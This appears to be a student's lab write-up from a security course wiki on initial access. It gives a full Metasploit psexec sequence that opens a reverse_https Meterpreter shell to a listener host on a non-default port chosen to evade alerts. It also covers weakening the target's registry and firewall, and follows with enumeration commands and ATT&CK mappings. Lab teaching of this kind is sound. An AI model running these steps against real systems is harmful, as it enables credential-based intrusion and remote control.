## [😱Main DOC 😱](https://github.com/sophialevasseur/SEC-335/wiki/Week-5-%E2%80%90-Initial-Access-and-Execution)

<img width="470" height="89" alt="image" src="https://github.com/user-attachments/assets/d53a6d3a-5888-49bc-a885-2bc13b7e6e78" />

# 💻Lab Setup💻

1. Ensure you have valid champuser credentials for the Windows 10 VM
2. Configure the Windows 10 VM to allow PSExec by adding the required registry key:
   * `REG ADD HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\system /v LocalAccountTokenFilterPolicy /t REG_DWORD /d 1 /f`
<img width="525" height="77" alt="image" src="https://github.com/user-attachments/assets/f5c71ecd-6bcb-44d7-ab16-c2f25f90d1ca" />

***


3. Disable the Windows Firewall on the target VM for this lab exercise

# 🌲Steps🌲
1. Search for and configure the PSExec module in Metasploit⚡
2. Set all required options (RHOST, SMBUSER, SMBPASS) and verify with show options⚡
3. Use a Meterpreter payload: windows/x64/meterpreter/reverse_https⚡
4. Use a non-default port (not 4444) to avoid triggering common alerts⚡
5. Execute the module and verify the Meterpreter session is established⚡
6. Run getuid to confirm your user security context⚡
7. Execute the following enumeration commands in Meterpreter and document each:⚡
   * ipconfig
   * sysinfo
   * ps
   * netstat -an
   * 5 additional enumeration commands of your choice

<img width="473" height="106" alt="image" src="https://github.com/user-attachments/assets/d2205f25-300a-48dd-b621-89b09e860d3e" />

## 🌹Kali Machine🌹 
### ⚡Set up PSExec in Metasploit⚡
* `msfconsole -q`
   * `use exploit/windows/smb/psexec`
   * `set payload windows/x64/meterpreter/reverse_https`
   * `set RHOST 10.0.17.66`
   * `set SMBUSER champuser`
   * `set SMBPASS <champuser's password>`
   * `set LHOST 10.0.17.49`
   * `set LPORT 8443`
   * `exploit`


# 💯Submission💯 
<img width="474" height="265" alt="image" src="https://github.com/user-attachments/assets/46e06259-c012-4062-bad8-66d78f8314e3" />

* Submit the following for each of the 9 commands: 
   1. the exact command you ran, 
   2. a video clip of YOUR enumeration executions, 
   3. an explanation paragraph describing what the output reveals to an attacker
   4. the MITRE ATT&CK technique ID. Also submit: a video of the PSExec module execution establishing the session, and a video of the screenshare module showing the Windows 10 desktop. 

| Enumeration LOLBIN | Command Executed| What it reveals to an attacker | MITRE ATT&CK technique ID |
| - | - | - | - |
| ipconfig | - | - | T1016 | 
| sysinfo | - | - | T1082 | 
| ps | - | - | T1059.001 | 
| netstat | `netstat -an` | - | T1049 | 
| whoami | - | - | T1033 | 
| tasklist | - | - | T1057 | 
| net | - | - | T1087 |
| arp | - | - | T1557.002 |
| route | - | - | T1016 |

### ❓Questions❓ 
1. Why would you use reverse_https instead of reverse_tcp? 
2. Why is using a non-default port important for operational security? 
3. Which of the 9 enumeration commands revealed the most valuable information for lateral movement and why? 
4. How does the getuid output confirm the stolen credential attack was successful?

